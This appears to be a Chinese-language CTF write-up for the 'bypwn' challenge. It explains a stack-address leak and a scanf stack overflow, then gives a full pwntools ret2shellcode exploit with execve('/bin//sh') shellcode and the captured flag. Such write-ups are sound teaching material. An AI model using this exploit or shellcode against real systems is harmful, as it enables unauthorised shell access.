---
title: bypwn 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2shellcode
categories:
  - - CTF题解
    - Pwn
date: 2026-12-06 20:57:03
---


# bypwn 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | DASCTF（2021） |
| Arch | `x86-64` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | 栈可执行（GNU_STACK 缺失） |
| PIE | `No PIE (0x400000)` |
| Stripped | `Yes` |
| libc | 2.23-0ubuntu11.3（本题用不到 libc） |
| 远端 | `7041e2468b36e915d6b86ebc.tcp-ctf2.dasctf.com:9999`（TLS + SNI） |

## 0x01 思路

两段输入，两个漏洞点。

**1）泄漏栈地址**（子函数 `sub_4007F9`）：

```c
char s[24];        // rbp-0x20
char *v2;          // rbp-8
memset(s, 0, 0x20);
puts("well you input:");
read(0, s, 0x20);  // 32 字节写进 24 字节 s，顺手盖掉 v2
v2 = strdup(s);    // strlen(s) 会越过 s 继续读栈
printf("check it, %s\n", v2);
```

发满 32 字节且不带 `\x00`，`strdup` 的 `strlen` 就会一路读到 saved rbp（即 main 的 rbp）才停，`printf` 把 main 的 rbp 原样吐出来。main 里 `buf = rbp-0x50`，栈地址直接算出来。

**2）ret2shellcode**（main）：

```c
char v4[72];       // rbp-0x50
v5 = sub_4007F9();
puts("EASY PWN PWN PWN~");
scanf("%s", v4);   // 无长度限制 -> 溢出
puts("bye~");
```

No canary + 栈可执行，直接把 `execve("/bin//sh")` 的 shellcode 放在 v4 开头，覆盖 saved rbp 和返回地址跳到 v4 即可。

## 0x02 利用

拿到 main 的 rbp 之后，`buf = rbp - 0x50`。`v4` 声明 72 字节，实际占满 `0x50`，所以 shellcode 之后先填到 `0x50`，再 8 字节是 saved rbp，最后 8 字节才是返回地址，返回地址写 buf 地址。

但是需要注意一下两个问题：

- `scanf("%s")` 遇空白（0x09-0x0d、0x20）就停止，所以 shellcode 和返回地址字节里都不能有空白；地址含空白字节就重开一次再来（约 18% 概率）。
- **scanf 必须收到空白符才提交**，payload 后面要补一个 `\n`，否则程序一直卡在 scanf 里，表现为「跳转没生效」——其实压根还没读进去。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='amd64', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './bypwn'
e = ELF('./bypwn')
libc = e.libc
# libc = ELF('')
host = "7041e2468b36e915d6b86ebc.tcp-ctf2.dasctf.com"
port = 9999
if args['RE']:
    io = remote(host, port, ssl=bool(args['SSL']), sni=host)
else:
    io = process('./bypwn')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))

# execve("/bin//sh", NULL, NULL)，字节里不能带空白（scanf 的分隔符）
SC = bytes.fromhex('4831f65648bf2f62696e2f2f736857545f6a3b58990f05')


def main():
    ru(b'well you input:')
    sd(b'A' * 32)                        # 撑满 24 字节缓冲并顶掉 v2，strlen 越过 NUL 读到 main 的 rbp
    ru(b'check it, ' + b'A' * 32)         # 32 个 A 之后紧跟的 6 字节就是 rbp
    rbp = u64(io.recv(6).ljust(8, b'\x00'))
    lg('main_rbp', rbp)

    buf = rbp - 0x50
    lg('buf', buf)

    payload  = SC + b'A' * (72 - len(SC))   # 填满 v4[72]
    payload += b'B' * 8                     # 补到 0x50
    payload += b'C' * 8                     # saved rbp
    payload += p64(buf)[:6]                 # 返回地址
    sd(payload + b'\n')                     # scanf("%s") 要有分隔符才提交


if __name__ == '__main__':
    main()
    ti()
```

## 0x04 Flag

```
CTF2{3c56b4e3-f325-45a4-8fb1-9443e1c0bc63}
```
